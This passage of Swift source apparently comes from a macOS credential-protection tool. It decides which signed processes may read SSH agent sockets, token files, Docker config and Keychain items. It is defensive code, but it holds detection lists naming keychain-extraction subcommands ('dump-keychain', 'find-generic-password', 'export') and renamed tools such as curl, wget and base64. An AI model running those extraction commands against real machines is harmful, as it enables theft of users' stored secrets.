        // 3f2. On opt-in Agent Workspace folders, exempt verified Apple platform desktop file & sync services
        //      (`Finder`, `QuickLook*`, `DesktopServicesHelper`, `iconservicesagent`, `fileproviderd`, `bird`, `revisiond`)
        //      so normal Finder browsing, QuickLook previews, and iCloud Drive sync never trigger workspace holds.
        if vault.category == .agentWorkspace && Self.isVerifiedAppleWorkspaceDesktopService(actor) {
            return .authorizedOwner("Verified macOS desktop/file service (\(actor.processName)) on workspace \(vault.name).")
        }

        // 3g. Verified 1Password or Secretive SSH Agent managing its own container `SSH_AUTH_SOCK` socket
        if vault.id == "shell.ssh",
           ProcessInspector.isSSHAgentSocketPath(touchedPath, homeDirectory: homeDirectory),
           let bundleID = actor.codeSignature.bundleID,
           actor.codeSignature.isSigned,
           actor.codeSignature.isValid,
           !actor.codeSignature.isAdHoc,
           !actor.hasInjectionOrDebugAbuse,
           actor.supplyChainManager == nil {
            let is1PasswordAgent = (bundleID == "com.1password.1password"
                || bundleID.hasPrefix("com.1password.")
                || bundleID.hasPrefix("com.agilebits.onepassword"))
                && actor.codeSignature.teamID == "2BUA8C4S2C"
                && (touchedPath.hasSuffix("/2BUA8C4S2C.com.1password/t/agent.sock") || touchedPath.hasSuffix("/.1password/agent.sock"))
            let isSecretiveAgent = (bundleID == "com.maxgoedjen.Secretive"
                || bundleID.hasPrefix("com.maxgoedjen.Secretive."))
                && actor.codeSignature.teamID == "Z72PRUAWF6"
                && touchedPath.hasSuffix("/com.maxgoedjen.Secretive.SecretAgent/Data/socket.ssh")
            if is1PasswordAgent || isSecretiveAgent {
                return .authorizedOwner("Verified signed SSH agent provider (\(bundleID)) for \(touchedPath).")
            }
        }

        if vault.id == "shell.tokens",
           actor.codeSignature.hasVerifiedDeveloperTeam,
           actor.codeSignature.teamID == "9BNSXJN65R",
           actor.supplyChainManager == nil,
           touchedPath == "\(homeDirectory)/.docker/config.json" {
            switch (actor.processName, actor.executablePath, actor.codeSignature.bundleID) {
            case ("com.docker.backend", "/Applications/Docker.app/Contents/MacOS/com.docker.backend", "com.docker.docker"):
                return .authorizedOwner("Verified Docker Desktop backend accessing its own configuration.")
            case ("com.docker.build", "/Applications/Docker.app/Contents/MacOS/com.docker.build", "com.docker")
                where directVNodeOpen && actor.uid == getuid() && homeDirectory.hasPrefix("/"):
                return .authorizedOwner("Verified Docker Desktop build service accessing its own configuration.")
            default:
                break
            }
        }

        // 4. Check CLI tool executable names — including version-suffixed vendor binaries (`gh-2.103.3`, `psql-17`)
        //    and official `#!` / wrapper CLIs (`npm`, `pnpm`, `yarn`, `twine`, `gem`, `bundle`, `composer`, `az`, `gcloud`, `gsutil`, `bq`, `aws`, `sam`)
        let scriptedCLI = !actor.hasInjectionOrDebugAbuse
            ? Self.resolveInterpreterBackedCLITool(processName: actor.processName, arguments: actor.arguments)
            : nil
        let effectiveCLIName: String = {
            if let scripted = scriptedCLI, matcher.allowedExecutableNames.contains(scripted.toolName) {
                return scripted.toolName
            }
            let canon = Self.canonicalVersionedCLIToolName(actor.processName)
            if matcher.allowedExecutableNames.contains(canon) {
                return canon
            }
            return actor.processName
        }()

        if matcher.allowedExecutableNames.contains(effectiveCLIName) {
            // Non-interactive shell scripts / `-c` one-liners / piped stdin shells must never inherit interactive history ownership
            if vault.id == "shell.history" {
                if Self.shellHistoryInteractiveShellNames.contains(effectiveCLIName),
                   !Self.isInteractiveHistoryShellOwner(actor) {
                    return .notOwner
                }
                if effectiveCLIName == "node", !Self.isInteractiveNodeREPLHistoryOwner(actor) {
                    return .notOwner
                }
            }
            // `bun` is both a JS/TS runtime (`bun steal.ts`, `bun -e ...`) and a package manager (`bun install`/`publish`);
            // only authorize `bun` on `shell.tokens` (`~/.npmrc`) for explicit package-manager subcommands without eval flags.
            if vault.id == "shell.tokens", effectiveCLIName == "bun",
               !Self.isBunPackageManagerSubcommand(actor.arguments) {
                return .notOwner
            }
            // Guard against a poisoned npm/pip/cargo install running `aws`, `ssh`, `git`, `docker`, or `gh` in a postinstall hook!
            if let pkg = actor.supplyChainManager {
                let pkgLower = pkg.lowercased()
                let isSameEcosystemPackageTool = matcher.allowedExecutableNames.contains(pkg)
                    && Self.cliMatchesScopedVaultTarget(
                        processName: pkgLower,
                        vaultID: vault.id,
                        touchedPath: touchedPath,
                        homeDirectory: homeDirectory
                    )
                if !isSameEcosystemPackageTool {
                    return .supplyChainAbuse(pkg)
                }
            }

            if let scripted = scriptedCLI, scripted.toolName == effectiveCLIName {
                // Verify both the runtime interpreter binary and the script/module entrypoint reside in trusted locations
                guard Self.isTrustedCLIInstallLocation(actor.executablePath, processName: actor.processName)
                    || (actor.codeSignature.hasVerifiedDeveloperTeam
                        && Self.matchesVerifiedCLIVendorTeam(processName: effectiveCLIName, teamID: actor.codeSignature.teamID)) else {
                    return .hijackedImpersonator(
                        "Untrusted interpreter '\(actor.processName)' for '\(effectiveCLIName)' running outside trusted prefixes (\(actor.executablePath))."
                    )
                }
                guard let resolvedEntrypoint = Self.resolveTrustedScriptedCLIEntrypointPath(
                    actor: actor,
                    rawEntrypoint: scripted.rawEntrypoint,
                    homeDirectory: homeDirectory
                ) else {
                    return .notOwner
                }
                if Self.isAppleSystemBinaryPath(actor.executablePath) {
                    guard actor.codeSignature.isValid && actor.codeSignature.isApplePlatformBinary && !actor.codeSignature.isAdHoc else {
                        return .hijackedImpersonator(
                            "Interpreter '\(actor.processName)' at system path \(actor.executablePath) lacks a valid Apple platform signature."
                        )
                    }
                }
                let isImmutableOrVendorSigned: Bool = {
                    let rootInterpreter = !Self.isUserBuildableStorePath(actor.executablePath)
                        && (Self.isAppleSystemBinaryPath(actor.executablePath)
                            || Self.isRootProtectedExecutablePath(actor.executablePath))
                    let rootEntrypoint = !Self.isUserBuildableStorePath(resolvedEntrypoint)
                        && Self.isRootProtectedExecutablePath(resolvedEntrypoint)
                    if rootInterpreter && rootEntrypoint {
                        return true
                    }
                    if actor.codeSignature.hasVerifiedDeveloperTeam,
                       Self.matchesVerifiedCLIVendorTeam(processName: effectiveCLIName, teamID: actor.codeSignature.teamID),
                       (rootEntrypoint || resolvedEntrypoint.hasPrefix("/Applications/")) {
                        return true
                    }
                    return false
                }()
                guard Self.cliMatchesScopedVaultTarget(
                    processName: effectiveCLIName,
                    vaultID: vault.id,
                    touchedPath: touchedPath,
                    homeDirectory: homeDirectory
                ) else {
                    return .notOwner
                }
                if !isImmutableOrVendorSigned {
                    return .unverifiedUserWritableOwner(
                        "'\(effectiveCLIName)' (\(actor.processName)) in user-writable location \(resolvedEntrypoint) requires code-hash-pinned approval for \(vault.name)."
                    )
                }
                return .authorizedOwner("Authorized CLI tool (\(effectiveCLIName)) for \(vault.name).")
            }

            let isVerifiedVendorSignedPluginBinary = actor.codeSignature.hasVerifiedDeveloperTeam
                && Self.matchesVerifiedCLIVendorTeam(
                    processName: effectiveCLIName,
                    teamID: actor.codeSignature.teamID,
                    signingIdentifier: actor.codeSignature.bundleID
                )
                && Self.isSafeVendorSignedPluginLocation(actor.executablePath, homeDirectory: homeDirectory)

            // Enforce trusted OS / package-manager / app-bundle installation prefixes — reject any binary running from
            // arbitrary user-writable locations (`/Users/...`, `/tmp/...`, `/var/tmp/...`, `/Volumes/...`, `./ssh`),
            // while allowing cryptographically verified vendor-signed binaries (e.g. GitHub-signed `gh-2.103.3` in IDE plugins).
            guard Self.isTrustedCLIInstallLocation(actor.executablePath, processName: actor.processName)
                || isVerifiedVendorSignedPluginBinary else {
                return .hijackedImpersonator(
                    "Untrusted binary '\(actor.processName)' running outside trusted system/toolchain prefixes (\(actor.executablePath))."
                )
            }
            // Binaries claiming Apple SSV system paths (`/bin`, `/usr/bin`, `/sbin`, `/usr/sbin`, `/usr/libexec`, `/System`)
            // MUST carry a valid Apple platform signature; binaries inside `/Applications/*.app/` (e.g. Docker CLI) must carry a valid vendor signature.
            if Self.isAppleSystemBinaryPath(actor.executablePath) {
                guard actor.codeSignature.isValid && actor.codeSignature.isApplePlatformBinary && !actor.codeSignature.isAdHoc else {
                    return .hijackedImpersonator(
                        "Binary '\(actor.processName)' at system path \(actor.executablePath) lacks a valid Apple platform signature."
                    )
                }
            } else if actor.executablePath.hasPrefix("/Applications/") || actor.executablePath.hasPrefix("/Library/Developer/") {
                guard actor.codeSignature.isSigned && actor.codeSignature.isValid && !actor.codeSignature.isAdHoc else {
                    return .hijackedImpersonator(
                        "App-bundled CLI '\(actor.processName)' at \(actor.executablePath) lacks a valid vendor signature."
                    )
                }
                guard actor.codeSignature.isApplePlatformBinary
                    || Self.matchesVerifiedCLIVendorTeam(
                        processName: effectiveCLIName,
                        teamID: actor.codeSignature.teamID,
                        signingIdentifier: actor.codeSignature.bundleID
                    ) else {
                    return .hijackedImpersonator(
                        "App-bundled CLI '\(actor.processName)' at \(actor.executablePath) is signed by unrecognized team '\(actor.codeSignature.teamID ?? "none")'."
                    )
                }
            } else if Self.isUserBuildableStorePath(actor.executablePath) || !Self.isRootProtectedExecutablePath(actor.executablePath) {
                // Homebrew (`/opt/homebrew`, user-owned) and Nix/Guix stores (`/nix/store`, where any local user can ask
                // `nix-daemon` to build a root-owned custom derivation named `ssh` or `aws` without sudo — CWE-269)
                // only grant automatic CLI ownership when signed by the tool's specific vendor Team ID;
                // ad-hoc, unsigned, or unrelated third-party binaries require explicit code-hash-pinned approval (CWE-863).
                let isVerifiedToolVendor = actor.codeSignature.hasVerifiedDeveloperTeam
                    && Self.matchesVerifiedCLIVendorTeam(
                        processName: effectiveCLIName,
                        teamID: actor.codeSignature.teamID,
                        signingIdentifier: actor.codeSignature.bundleID
                    )
                if !isVerifiedToolVendor {
                    return .unverifiedUserWritableOwner(
                        "'\(actor.processName)' in user-writable location \(actor.executablePath) lacks a verified vendor signature for \(vault.name). Allowing it pins approval to this exact binary."
                    )
                }
            }
            // Enforce per-tool credential scoping inside multi-tool vaults (`shell.tokens` & `shell.cloudkube`)
            // so e.g. `docker` cannot read `~/.npmrc` or `~/.pgpass`, and `kubectl` cannot read `~/.config/gcloud`.
            guard Self.cliMatchesScopedVaultTarget(
                processName: effectiveCLIName,
                vaultID: vault.id,
                touchedPath: touchedPath,
                homeDirectory: homeDirectory
            ) else {
                return .notOwner
            }
            return .authorizedOwner("Authorized CLI tool (\(actor.processName)) for \(vault.name).")
        }

        return .notOwner
    }

    private static func isSafeVendorSignedPluginLocation(_ execPath: String, homeDirectory: String) -> Bool {
        guard execPath.hasPrefix("/"),
              !execPath.hasPrefix(dataVolumeRoot + "/"),
              !execPath.contains("/../") else {
            return false
        }
        let normHome = normalizePath(homeDirectory, homeDirectory: homeDirectory)
        let forbiddenRoots = [
            "/tmp/", "/private/tmp/", "/var/tmp/", "/private/var/tmp/",
            "\(normHome)/Downloads/", "\(normHome)/Desktop/"
        ]
        return !forbiddenRoots.contains { execPath.hasPrefix($0) }
    }

    private static func resolveTrustedScriptedCLIEntrypointPath(
        actor: ProcessInfoRecord,
        rawEntrypoint: String,
        homeDirectory: String
    ) -> String? {
        let trustedScriptPrefixes = [
            "/usr/",
            "/System/",
            "/Library/",
            "/opt/homebrew/",
            "/usr/local/",
            "/opt/local/",
            "/Applications/"
        ]
        if rawEntrypoint.hasPrefix("module:") {
            guard let resolved = actor.resolveVerifiableScriptFile(homeDirectory: homeDirectory) else {
                return nil
            }
            return trustedScriptPrefixes.contains(where: { resolved.canonicalPath.hasPrefix($0) })
                ? resolved.canonicalPath
                : nil
        }
        guard rawEntrypoint.hasPrefix("/") else {
            return nil
        }
        let normLexical = normalizePath(rawEntrypoint, homeDirectory: homeDirectory)
        let resolvedPath: String
        if let realPtr = Darwin.realpath(normLexical, nil) {
            defer { free(realPtr) }
            resolvedPath = normalizePath(String(cString: realPtr), homeDirectory: homeDirectory)
        } else {
            resolvedPath = normLexical
        }
        guard !resolvedPath.contains("/../"),
              trustedScriptPrefixes.contains(where: { resolvedPath.hasPrefix($0) }) else {
            return nil
        }
        return resolvedPath
    }

    private static let verifiedCLIVendorTeamsByExecutable: [String: Set<String>] = [
        // Amazon Web Services (`AWSCLIV2.pkg`, `aws-sam-cli`)
        "aws": ["94KV3E626L"],
        "sam": ["94KV3E626L"],
        // Microsoft Corporation (`azure-cli`)
        "az": ["UBF8T346G9"],
        // Google LLC (`google-cloud-sdk`) & Docker Desktop bundled `kubectl` (`9BNSXJN65R`)
        "gcloud": ["EQHXZ8M8AV"],
        "gsutil": ["EQHXZ8M8AV"],
        "bq": ["EQHXZ8M8AV"],
        "kubectl": ["EQHXZ8M8AV", "9BNSXJN65R"],
        // Docker Inc. (`docker` & official CLI plugins / credential helpers)
        "docker": ["9BNSXJN65R"],
        "docker-buildx": ["9BNSXJN65R"],
        "docker-compose": ["9BNSXJN65R"],
        "docker-credential-desktop": ["9BNSXJN65R"],
        "docker-credential-osxkeychain": ["9BNSXJN65R"],
        // GitHub, Inc. (`gh`)
        "gh": ["VEKTX9H2N7"],
        // AgileBits Inc. (`1Password CLI`)
        "op": ["2BUA8C4S2C"],
        // GPGTools GmbH (`MacGPG2` / GPG Suite)
        "gpg": ["PKV8ZPD836"],
        "gpg2": ["PKV8ZPD836"],
        "gpg-agent": ["PKV8ZPD836"],
        "gpgconf": ["PKV8ZPD836"],
        "keyboxd": ["PKV8ZPD836"],
        "pinentry-mac": ["PKV8ZPD836"],
        // HashiCorp, Inc. (`terraform`)
        "terraform": ["D38WU7D763"],
        // Anthropic PBC (`claude`) & OpenAI (`codex`)
        "claude": ["Q6L2SF6YDW"],
        "codex": ["2DC432GLL2"]
    ]

    private static let disallowedRenamedVendorRuntimeIdentifiers: Set<String> = [
        "python", "python3", "pypy", "pwsh", "powershell", "node", "nodejs", "bun", "deno",
        "ruby", "perl", "php", "bash", "zsh", "sh", "fish", "curl", "wget", "sqlite3",
        "lldb", "lldb-rpc-server", "lldb-mcp", "security", "osascript", "cat", "cp", "mv",
        "dd", "rsync", "tar", "zip", "ditto", "openssl", "base64", "jq", "yq", "swift", "clang"
    ]

    public static func matchesVerifiedCLIVendorTeam(
        processName: String,
        teamID: String?,
        signingIdentifier: String? = nil
    ) -> Bool {
        let canonical = canonicalVersionedCLIToolName(processName).lowercased()
        guard let team = teamID, !team.isEmpty,
              let allowedTeams = verifiedCLIVendorTeamsByExecutable[canonical],
              allowedTeams.contains(team) else {
            return false
        }
        if let rawSigID = signingIdentifier?.lowercased().trimmingCharacters(in: .whitespacesAndNewlines),
           !rawSigID.isEmpty {
            let sigTail = rawSigID.split(separator: ".").last.map(String.init) ?? rawSigID
            if disallowedRenamedVendorRuntimeIdentifiers.contains(rawSigID)
                || disallowedRenamedVendorRuntimeIdentifiers.contains(sigTail)
                || rawSigID.hasPrefix("org.python.")
                || rawSigID.hasPrefix("com.microsoft.powershell")
                || rawSigID.hasPrefix("org.nodejs.") {
                return false
            }
        }
        return true
    }

    private static func isUntrustedStagingBundleLocation(_ execPath: String, homeDirectory: String) -> Bool {
        guard !execPath.isEmpty else { return false }
        let normHome = normalizePath(homeDirectory, homeDirectory: homeDirectory)
        let homeInTmp = normHome.hasPrefix("/tmp/")
            || normHome.hasPrefix("/private/tmp/")
            || normHome.hasPrefix("/var/tmp/")
            || normHome.hasPrefix("/private/var/tmp/")
        let normExec = normalizePath(execPath, homeDirectory: normHome)
        if normExec.hasPrefix("\(normHome)/Downloads/") {
            return true
        }
        if !homeInTmp,
           (normExec.hasPrefix("/tmp/")
            || normExec.hasPrefix("/private/tmp/")
            || normExec.hasPrefix("/var/tmp/")
            || normExec.hasPrefix("/private/var/tmp/")) {
            return true
        }
        return false
    }

    private static func isBunPackageManagerSubcommand(_ arguments: [String]) -> Bool {
        let allowedSubcommands: Set<String> = [
            "install", "i", "add", "a", "remove", "rm", "update", "publish",
            "pm", "outdated", "info", "link", "unlink", "audit", "patch"
        ]
        var idx = 1
        while idx < arguments.count {
            let tok = arguments[idx]
            if tok == "--" { return false }
            if tok == "-e" || tok == "--eval" || tok == "-p" || tok == "--print"
                || tok.hasPrefix("-e") || tok.hasPrefix("--eval=") || tok.hasPrefix("--print=") {
                return false
            }
            if tok == "--cwd" || tok == "-c" || tok == "--config" || tok == "--backend" || tok == "--registry" {
                idx += 2
                continue
            }
            if tok.hasPrefix("-") {
                idx += 1
                continue
            }
            return allowedSubcommands.contains(tok.lowercased())
        }
        return false
    }

    private static func resolveScopedRuleCLITool(for actor: ProcessInfoRecord, in vault: ProtectedVault) -> String? {
        let matcher = vault.ownerMatcher
        if !actor.hasInjectionOrDebugAbuse,
           let scripted = resolveInterpreterBackedCLITool(processName: actor.processName, arguments: actor.arguments),
           matcher.allowedExecutableNames.contains(scripted.toolName) {
            return scripted.toolName
        }
        let canon = canonicalVersionedCLIToolName(actor.processName)
        if matcher.allowedExecutableNames.contains(canon) {
            return canon
        }
        if matcher.allowedExecutableNames.contains(actor.processName) {
            return actor.processName
        }
        return nil
    }

    static func violatesMultiToolVaultScoping(
        actor: ProcessInfoRecord,
        vault: ProtectedVault,
        touchedPath: String,
        homeDirectory: String
    ) -> Bool {
        let multiToolScopedVaultIDs: Set<String> = [
            "shell.tokens", "shell.cloudkube", "shell.ai_agents", "shell.cloud_clis", "shell.aws"
        ]
        guard multiToolScopedVaultIDs.contains(vault.id),
              let scopedCLI = resolveScopedRuleCLITool(for: actor, in: vault) else {
            return false
        }
        return !cliMatchesScopedVaultTarget(
            processName: scopedCLI,
            vaultID: vault.id,
            touchedPath: touchedPath,
            homeDirectory: homeDirectory
        )
    }

    private static let dangerousSecuritySubcommands: Set<String> = [
        "dump-keychain",
        "find-generic-password",
        "find-internet-password",
        "find-key",
        "dump-trust-settings",
        "trust-settings-export",
        "export",
        "export-smartcard"
    ]

    static func hasInlineShellCommandFlag(_ arguments: [String]) -> Bool {
        for arg in arguments.dropFirst() {
            if arg == "--" || !arg.hasPrefix("-") {
                return false
            }
            if arg == "--command" || arg.hasPrefix("--command=") {
                return true
            }
            if !arg.hasPrefix("--") && arg.dropFirst().contains("c") {
                return true
            }
        }
        return false
    }

    /// Returns `true` when `/usr/bin/security` top-level options enable interactive/stdin command reading
    /// (`-i` or `-p <prompt>`, including clustered flags like `-qi` or `-vp`, per `security(1)` `getopt("hilp:qv")`).
    public static func isSecurityInteractiveStdinInvocation(arguments: [String]) -> Bool {
        parseDirectSecurityInvocation(arguments) == "interactive (-i)"
    }

    public struct SecurityPasswordQuery: Equatable, Sendable {
        public let subcommand: String
        public let service: String
        public let account: String?
        public let hasExtraOperands: Bool
    }

    /// Parses single-item `/usr/bin/security find-generic-password` / `find-internet-password` flags
    /// (`getopt("a:c:C:D:gG:j:l:s:t:w")` / internet equivalents), extracting `-s <service>` and `-a <account>`
    /// (including clustered forms like `-wa <account>`) and flagging any custom `.keychain` or trailing operands.
    public static func parseSecurityPasswordQuery(_ arguments: [String]) -> SecurityPasswordQuery? {
        guard arguments.count >= 3,
              !isSecurityInteractiveStdinInvocation(arguments: arguments) else {
            return nil
        }
        var idx = 1
        while idx < arguments.count {
            let tok = arguments[idx]
            if tok == "--" {
                idx += 1
                break
            }
            guard tok.hasPrefix("-"), tok.count > 1 else { break }
            idx += 1
        }
        guard idx < arguments.count else { return nil }
        let sub = arguments[idx].lowercased()
        guard sub == "find-generic-password" || sub == "find-internet-password" else {
            return nil
        }
        idx += 1

        let valueOptions: Set<Character> = [
            "a", "c", "C", "D", "G", "j", "l", "s", "t", "d", "p", "P", "r", "M"
        ]
        let boolOptions: Set<Character> = ["g", "w", "A", "q", "v"]

        var service: String?
        var account: String?
        var hasExtraOperands = false

        while idx < arguments.count {
            let arg = arguments[idx]
            if arg == "--" {
                if idx + 1 < arguments.count { hasExtraOperands = true }
                break
            }
            guard arg.hasPrefix("-"), arg.count > 1 else {
                hasExtraOperands = true
                idx += 1
                continue
            }
            let chars = Array(arg.dropFirst())
            var cIdx = 0
            while cIdx < chars.count {
                let ch = chars[cIdx]
                if valueOptions.contains(ch) {
                    let attached = String(chars[(cIdx + 1)...])
                    let val: String
                    if !attached.isEmpty {
                        val = attached
                    } else if idx + 1 < arguments.count {
                        idx += 1
                        val = arguments[idx]
                    } else {
                        return nil
                    }
                    if ch == "s" {
                        guard service == nil else { return nil }
                        service = val
                    }
                    if ch == "a" { account = val }
                    break
                } else if boolOptions.contains(ch) {
                    cIdx += 1
                } else {
                    hasExtraOperands = true
                    break
                }
            }
            idx += 1
        }

        guard let svc = service, !svc.isEmpty else { return nil }
        return SecurityPasswordQuery(
            subcommand: sub,
            service: svc,
            account: account,
            hasExtraOperands: hasExtraOperands
        )
    }

    /// Verifies first-party vendor-signed CLI helpers (such as Google LLC `EQHXZ8M8AV` Antigravity `language_server` and `agy`)
    /// when reading strictly their own scoped Keychain items via `/usr/bin/security find-generic-password`.
    private static func evaluateVerifiedFirstPartyKeychainCLIOwner(
        actor: ProcessInfoRecord,
        subcommand: String,
        vault: ProtectedVault,
        homeDirectory: String,
        callerSignatureInspector: ((Int32, UInt64, UInt64, String) -> CodeSignatureSummary)?
    ) -> PolicyDecision? {
        guard subcommand == "find-generic-password",
              vault.id == "pm.keychain",
              actor.executablePath == "/usr/bin/security",
              actor.codeSignature.isValid,
              actor.codeSignature.isApplePlatformBinary,
              !actor.codeSignature.isAdHoc,
              !actor.hasInjectionOrDebugAbuse,
              actor.supplyChainManager == nil,
              let caller = actor.keychainCaller,
              let query = parseSecurityPasswordQuery(actor.arguments),
              !query.hasExtraOperands else {
            return nil
        }

        let normHome = normalizePath(homeDirectory, homeDirectory: homeDirectory)
        let untrustedCallerRoots = [
            "/tmp/", "/private/tmp/", "/var/tmp/", "/private/var/tmp/", "\(normHome)/Downloads/"
        ]
        if actor.ancestry.contains(where: { anc in
            untrustedCallerRoots.contains(where: { anc.executablePath.hasPrefix($0) })
        }) {
            return nil
        }

        // Google LLC (`EQHXZ8M8AV`) Antigravity / Gemini helpers reading Antigravity's own Keychain namespaces
        let googleAntigravityCallers: Set<String> = [
            "/Applications/Antigravity.app/Contents/Resources/bin/language_server",
            "/Applications/Antigravity IDE.app/Contents/Resources/bin/language_server",
            "/Applications/Gemini.app/Contents/Helpers/agy",
            "\(normHome)/.gemini/bin/agy"
        ]
        guard googleAntigravityCallers.contains(caller.executablePath) else {
            return nil
        }

        let isAntigravityOwnedService: Bool = {
            switch query.service {
            case "antigravity.plugins", "antigravity.byok":
                return true
            case "gemini":
                guard let acct = query.account else { return false }
                return acct == "antigravity-unified" || acct.hasPrefix("antigravity-")
            default:
                return false
            }
        }()
        guard isAntigravityOwnedService else {
            return nil
        }

        let startUs = caller.startTimeMicroseconds ?? 0
        let inspectCaller = callerSignatureInspector ?? { pid, sec, usec, path in
            CodeSignatureInspector.shared.inspectLiveProcess(pid: pid, startSec: sec, startUsec: usec, executablePath: path)
        }
        let callerSig = inspectCaller(
            caller.pid,
            startUs / 1_000_000,
            startUs % 1_000_000,
            caller.executablePath
        )
        guard callerSig.isSigned,
              callerSig.isValid,
              !callerSig.isAdHoc,
              callerSig.teamID == "EQHXZ8M8AV" else {
            return nil
        }

        // If `caller.pid` is a live local PID and no synthetic inspector was injected, also reject DYLD_*/hook env injection on the caller
        if callerSignatureInspector == nil && caller.pid > 1 {
            let callerEnv = ProcessInspector.argumentsAndEnvironment(for: caller.pid).env
            if !ProcessInspector.detectSuspiciousEnvironmentFlags(in: callerEnv, isElectronExec: false).isEmpty {
                return nil
            }
        }

        return PolicyDecision(
            vault: vault,
            touchedPath: "Keychain query (\(query.service))",
            operation: "queries",
            verdict: .allowed,
            threatKind: .ownerAccess,
            reason: "Verified Google Antigravity helper (\(caller.name)) accessing its own Keychain service (\(query.service))."
        )
    }

    public static func detectSecurityCLIExtractionMode(
        processName: String,
        arguments: [String],
        isInlineShell: Bool = false
    ) -> String? {
        let lowerName = processName.lowercased()
        if lowerName == "security" {
            return parseDirectSecurityInvocation(arguments)
        }
        guard isInlineShell else { return nil }
        for arg in arguments.dropFirst() {
            let separators = CharacterSet(charactersIn: ";|&\n()")
            for clause in arg.components(separatedBy: separators) {
                let tokens = clause
                    .split(whereSeparator: { $0 == " " || $0 == "\t" })
                    .map { $0.trimmingCharacters(in: CharacterSet(charactersIn: "\"'")) }
                guard let secIdx = tokens.firstIndex(where: {
                    let low = $0.lowercased()
                    return low == "security" || low.hasSuffix("/security")
                }) else {
                    continue
                }
                if let hit = parseDirectSecurityInvocation(Array(tokens[secIdx...])) {
                    return hit
                }
            }
        }
        return nil
    }

    private static func parseDirectSecurityInvocation(_ tokens: [String]) -> String? {
        guard tokens.count >= 2 else { return nil }
        var idx = 1
        var sawHelpOption = false

        // Parse top-level `security [-hilqv] [-p prompt]` options preceding the subcommand (CWE-863)
        while idx < tokens.count {
            let tok = tokens[idx]
            if tok == "--" {
                idx += 1
                break
            }
            guard tok.hasPrefix("-"), tok.count > 1 else {
                break
            }
            for ch in tok.dropFirst() {
                if ch == "i" || ch == "p" {
                    return "interactive (-i)"
                }
                if ch == "h" {
                    sawHelpOption = true
                }
            }
            idx += 1
        }

        if sawHelpOption || idx >= tokens.count {
            return nil
        }

        let sub = tokens[idx].lowercased()
        if sub == "help" {
            return nil
        }
        if dangerousSecuritySubcommands.contains(sub) {
            return sub
        }
        if sub == "unlock-keychain" {
            let rest = tokens[(idx + 1)...]
            if rest.contains(where: { $0 == "-p" || $0.hasPrefix("-p") }) {
                return "unlock-keychain"
            }
        }
        return nil
    }

    /// Returns the `<batchfile>` argument passed to `sftp -b <batchfile>` (including attached `-b-` or clustered `-qb -`), if any.
    public static func extractSFTPBatchFileOperand(_ arguments: [String]) -> String? {
        let sftpValueOptions: Set<Character> = ["B", "b", "c", "D", "F", "i", "J", "l", "o", "P", "R", "S", "s", "X"]
        var idx = 1
        while idx < arguments.count {
            let arg = arguments[idx]
            if arg == "--" {
                break
            }
            if !arg.hasPrefix("-") || arg == "-" {
                idx += 1
                continue
            }
            let chars = Array(arg.dropFirst())
            var cIdx = 0
            while cIdx < chars.count {
                let ch = chars[cIdx]
                if ch == "b" {
                    let remainder = String(chars[(cIdx + 1)...])
                    if !remainder.isEmpty {
                        return remainder
                    }
                    return (idx + 1 < arguments.count) ? arguments[idx + 1] : nil
                }
                if sftpValueOptions.contains(ch) {
                    if cIdx + 1 == chars.count {
                        idx += 1
                    }
                    break
                }
                cIdx += 1
            }
            idx += 1
        }
        return nil
    }

    public static func isSFTPStdinBatchMode(_ arguments: [String]) -> Bool {
        guard let batch = extractSFTPBatchFileOperand(arguments) else { return false }
        return batch == "-" || batch == "/dev/stdin" || batch == "/dev/fd/0"
    }

    public static func isAppleSystemBinaryPath(_ execPath: String) -> Bool {
        guard !execPath.hasPrefix(dataVolumeRoot + "/") else { return false }
        let appleRoots = ["/bin/", "/usr/bin/", "/sbin/", "/usr/sbin/", "/usr/libexec/", "/System/"]
        return appleRoots.contains { execPath.hasPrefix($0) }
    }

    /// Returns `true` only when the executable AND every parent directory up to `/` are regular (non-symlink) entries
    /// owned by root and not group/world-writable — i.e. a non-root process cannot have planted or replaced it
    /// (e.g. `/usr/local/MacGPG2/bin/gpg`, `/opt/local/bin/*`, `/nix/store/*`). Homebrew under `/opt/homebrew` is user-owned.
    public static func isRootProtectedExecutablePath(_ execPath: String) -> Bool {
        guard execPath.hasPrefix("/"), !execPath.contains("/../") else { return false }
        var current = execPath
        var isLeaf = true
        while true {
            var st = stat()
            guard lstat(current, &st) == 0 else { return false }
            let fmt = st.st_mode & S_IFMT
            if isLeaf {
                guard fmt == S_IFREG else { return false }
            } else {
                guard fmt == S_IFDIR else { return false }
            }
            guard st.st_uid == 0, (st.st_mode & mode_t(0o022)) == 0 else { return false }
            if current == "/" { return true }
            current = (current as NSString).deletingLastPathComponent
            if current.isEmpty { return false }
            isLeaf = false
        }
    }

    /// Verifies that an Apple Platform process (`allowedAppleProcessNames`) executes strictly from a sealed/SIP-protected
    /// macOS system path matching `processName` (preventing copies of `/bin/cat` or `/usr/bin/sqlite3` renamed to `secd`,
    /// `cloudd`, `imagent`, `maild`, or `ssh-keygen` in `/tmp`, `~`, or `/opt/homebrew` from masquerading as Apple owners — CWE-290).
    public static func isApplePlatformInstallLocation(_ execPath: String, processName: String) -> Bool {
        guard !processName.isEmpty,
              !execPath.hasPrefix(dataVolumeRoot + "/"),
              !processName.contains("/"),
              !execPath.contains("/../"),
              ProcessInspector.fastLastPathComponent(execPath) == processName else {
            return false
        }
        let appleSystemPrefixes = [
            "/System/Library/",
            "/System/Applications/",
            "/System/Volumes/Preboot/Cryptexes/",
            "/System/Cryptexes/",
            "/System/iOSSupport/",
            "/Applications/Safari.app/",
            "/usr/libexec/",
            "/usr/sbin/",
            "/usr/bin/",
            "/bin/",
            "/sbin/",
            "/Library/Apple/"
        ]
        return appleSystemPrefixes.contains { execPath.hasPrefix($0) }
    }

    /// Multi-user build stores (`/nix/store/`, `/gnu/store/`) are owned by `root` on disk, yet any unprivileged local
    /// user can build and materialize arbitrary binaries there via `nix-build` / `nix-daemon` without root credentials (`CWE-269`).
    public static func isUserBuildableStorePath(_ execPath: String) -> Bool {
        execPath.hasPrefix("/nix/store/") || execPath.hasPrefix("/gnu/store/")
    }

    public static func isTrustedCLIInstallLocation(_ execPath: String, processName: String) -> Bool {
        guard !processName.isEmpty,
              !execPath.hasPrefix(dataVolumeRoot + "/"),
              !processName.contains("/"),
              !execPath.contains("/../"),
              ProcessInspector.fastLastPathComponent(execPath) == processName else {
            return false
        }
        let trustedPrefixes = [
            "/bin/",
            "/usr/bin/",
            "/sbin/",
            "/usr/sbin/",
            "/usr/libexec/",
            "/System/",
            "/Library/Developer/",
            "/opt/homebrew/",
            "/usr/local/",
            "/opt/local/",
            "/nix/store/",
            "/Applications/"
        ]
        return trustedPrefixes.contains { execPath.hasPrefix($0) }
    }

